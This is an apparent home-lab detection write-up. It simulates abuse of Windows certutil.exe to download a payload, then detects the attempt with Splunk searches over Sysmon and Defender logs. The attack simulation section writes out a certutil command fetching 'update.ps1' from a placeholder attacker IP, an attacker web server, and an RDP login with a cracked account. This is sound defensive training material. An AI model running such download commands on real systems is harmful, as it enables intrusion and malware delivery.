# LOLBin Abuse Attempt Detection
*  **Using `certutil.exe`**

<br>

| Category | Details |
| :--- | :--- |
| **MITRE ATT&CK** | [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) & [T1218: System Binary Proxy Execution](https://attack.mitre.org/techniques/T1218/) |
| **Tactic** | Defense Evasion / Command and Control |
| **Attacker** | Kali Linux VM (`192.168.20.12`) |
| **Target** | Windows 10 VM (`192.168.20.13`) |
| **Log Source** | Sysmon (`index=sysmon`), Windows Defender Operational Log (`index=wineventlog`) |
| **Main Events** | Sysmon ID 1 (Process Creation); Windows Defender ID 1116 (**Defender Detected a threat**), Windows Defender ID 1117 (**Defender Successfully Took Action on a threat**) |

<br><br>

## Summary
From initial access of RDP through brute force/powershell attacks, used `certutil.exe` to download a file through command line interface from the Kali Linux VM instead of a PowerShell or browser download. `certutil.exe` is a legit built-in Windows command line utility.
* A "LOLBin" (Living-Off-the-Land Binary) is a trusted, built-in operating systems utility that attackers re-use maliciously to do something it wasn't designed for. In this case the attacker is attempting to use `certutil.exe` to download a file remotely . 
* LOLBin Abuse is popular amongst attackers due to being able to run attacks covertly under already-built in tools from the operating system, instead of having attacks be more noticeable with custom commands/malware.
* Reference for this LOLBin Abuse attack comes from the [LOLBAS project](https://lolbas-project.github.io/)

<br><br>

## Before Running...
* **Ensure Sysmon is running** (`index=sysmon`, check [Project Setup](../setup.md), Part 5)
    * In PowerShell:
 ```bash
        Get-Service Sysmon64
```
* **Confirm Sysmon is sending log data to Splunk**, (check [Project Setup Splunk Addons](../setup.md#add-ons) and [Project Setup, Universal Forwarder](../setup.md#universal-forwarder))
* **Confirm a working RDP session** to the Windows VM using the account cracked (`trant`) via methods within the brute force detection

## Attack Simulation

### Reboot the Web Server in Kali Linux:
```bash
cd ~/web && python3 -m http.server 8080
```
| Script | What it does |
| :--- | :--- |
| `cd ~/web` | Changes directory to `web` from the home folder |
| `&&` | Execute the command after this, **only** if the first one works |
| `python3 -m http.server 8080` |  Launches a Python built-in server on TCP port 8080 to serve files over | 

![Booting up Kali Web Server](../images/LOLbin_webserver.png)

<br><br>

### RDP into the Victim Machine Again:
```
xfreerdp3 /v:<Victim_IP> /u:<Victim Account Name> /cert:ignore +clipboard
```

Reference [suspicious_powershell_detection.md, RDP into the victim machine](03-suspicious_powershell_detection.md#rdp-into-the-victim-machine),  for command breakdown.

![RDP into the victim machine again](../images/LOLbin-rdp-login.png)

<br><br>

### Attempt to download `update.ps1` using `certutil.exe` inside Windows 10 Command Prompt:
```
certutil.exe -urlcache -split -f http://<Attacker_IP>:8080/update.ps1 payload.ps1
```
| Script | What it does |
| :--- | :--- |
| `certutil.exe` | A built-in Windows utility used for managing certificates (and not for downloading files) |
| `-urlcache` | `certutil.exe`'s web cache feature which keeps file copies retrieved from the web |
| `-split` | 'Splits' out certain parts of the certificate data which means it saves them to files, which is a method to have the payload downloaded to disk with it. |
| `-f` | Means to download even if there's a copy saved (**force**) |
| `http://<Attacker_IP>:8080/update.ps1` | Location from Kali web server, where the file is located |
| `payload.ps1` | Name of file attempted to be downloaded to Windows 10 VM disk | 

<br>

**Results:**
![Certutil Abuse Blocked by Windows Security](../images/RDP-window-cmd-attempt.png)
* This shows that the command was **blocked by Windows Security**, recognizing the attack, and replying `Access is Denied`

* **Windows Security Notification sent right after attack command:**

<br>

![Windows Security Notification of LOLBin Abuse](../images/windows-security-notification.png)
* Reads **Threats found** 

<br><br>

## Detection
* SPL searches should be within the correct timeframe (usually **within the last 15 minutes**)

### Confirm that Windows Defender Recorded the Attack:
* Go to **Windows Security → Virus & threat protection → Protection history**
    * Click on latest entry to see if the attack was picked up:
![Windows Security Protection History](../images/windows-security-threat-history.png)
* This reads **"The program is dangerous and executes commands from an attacker"**
* Also states that the **status of the attack** is `Removed`
* Reveals the entire **LOLBin Abuse command**

<br><br>

### Checking if Sysmon logged this Attempt in Splunk:
```
index=sysmon EventCode=1 Image="*\\certutil.exe" | table _time, User, ParentImage, CommandLine
```
| Line | What it does |
| :--- | :--- |
| `index=sysmon EventCode=1` | Filters search for only **process creation events** from Sysmon |
| `Image="*\\certutil.exe"` | Filters search to only `certutil.exe` process events |
| `table _time, User, ParentImage, CommandLine` | Makes a table with columns for **time of event**, **which user created the event**, **what launched it** (filepath), and the **full command** |

<br>

**Results:**
![Sysmon certutil Process Creation Search](../images/certutil-command-notfound-splunk.png)
* This shows **no results** for `certutil.exe` Sysmon process creation events
    * Showcases that Microsoft Defender took action and blocked the malicious command **before** the process could even be logged by Sysmon

<br><br>

### Check Window Defender's Logs in Splunk:
```
index=wineventlog source="*Windows Defender*" (EventCode=1116 OR EventCode=1117) | table _time, EventCode, Message
```
| Line | What it does |
| :--- | :--- |
| `index=wineventlog source="*Windows Defender*"` | From the index `wineventlog`, this narrows down logs that has names containing "Windows Defender" |
| `EventCode=1116` | Windows Defender **detected** a threat |
| `EventCode=1117` | Defender successfully **took action** on a threat |
| `table _time, EventCode, Message` | Creates a table with columns of **time of event**, the **event code**, and **Microsoft Defenders threat description/message** |

<br>

**Results:**
![Microsoft Defenders Splunk Search](../images/microsoft-defenders-LOLBin-detection.png)
* Search displays **one event with EventCode 1117** and **one event with EventCode=1116** occuring at around the same time (`2026-12-28 13:54` to `2026-12-28 13:55`) as the actual attack occurence
    * This shows that Microsoft Defender's first **detected** the malicious command (EventCode=1116 at `2026-12-28 13:54:46`), then **took actions** on the threat (EventCode=1117 at `2026-12-28 13:55:02`)
* Shows no "`Message`" due to a highly probable **wrong fieldname**

<br><br>

## Analyst Assessment
* **Who:** User `trant`
* **What happened:** A built-in trusted Windows command-line binary used to manage certificates (`certutil.exe`) was used by an outsider threat in a command to attempt to download a file from an external host. Windows Security managed to detect and block the command before it could process
* **When:** `2026-12-28 18:54:46` UTC
* **Severity:** Medium: Due to the proces being blocked by Windows Security, no outcome in any malicious files downloaded to the disk. Though, the attempts shows that an unauthorized host has access to the account and is actively implementing other tools 
* **Verdict:** True positive : since the trusted binary abuse was simulated for project purposes

<br><br>

## Next Steps
* Confirm that the file `payload.ps1`, or any other unauthorized download is actually **not** on the disk
* Confirm that the attacker did not attempt/succeed using any other authorized Microsoft binaries, such as `bitsadmin.exe`, `mshta.exe`, or `regsvr32.exe`
* Run further Microsoft Defender scan for assurance
* Escalate the situation, even if access to the account was blocked, and preserve any Microsoft Defender's logs for forensics
* Continue to collect Microsoft Defender logs to surveil for further exploit attempts

<br><br>

## Limitations/False Positives
* **Searching for only `Image` names won't work effectively in real environments**
    * Since undiscovered LOLBins are constantly being exploited everyday, SOC analysts must be able to detect unusual parent-child process pairings instead of just fixed `Image` value name filters (like `Image="*\\certutil.exe"`)
* **Real Software Update/Installer tools can be detected as false positives for LOLBin Abuse**
    * Some installers/update software sometimes pass a URL to these binaries to carry out legitimate processes
* **Possibility of renamed binaries**
    * The Splunk searches search for specific binary names (such as `certutil.exe`), which can be evaded using Binary Renaming/Masquerading from [MITRE ATT&CK T1036.003: Masquerading: Rename Legitimate Utilities](https://attack.mitre.org/techniques/T1036/003/) 

<br><br>

## Lessons Learned
* **Even with built-in security controls that block an attack** before Sysmon logs can detect it, attack attempts are **still true positive events** that should be documented
* Pulling **no results from one log does not mean that no events occurred** (Sysmon logs compared to Microsoft Defenders logs) 
* Being able to **search for behavior** (such as a tool and a URL) **is able to pull more true positive detections** than just searching for a single binary name alone.
* Even tools that are considered to be **'trusted' can be abused** for harmful intentions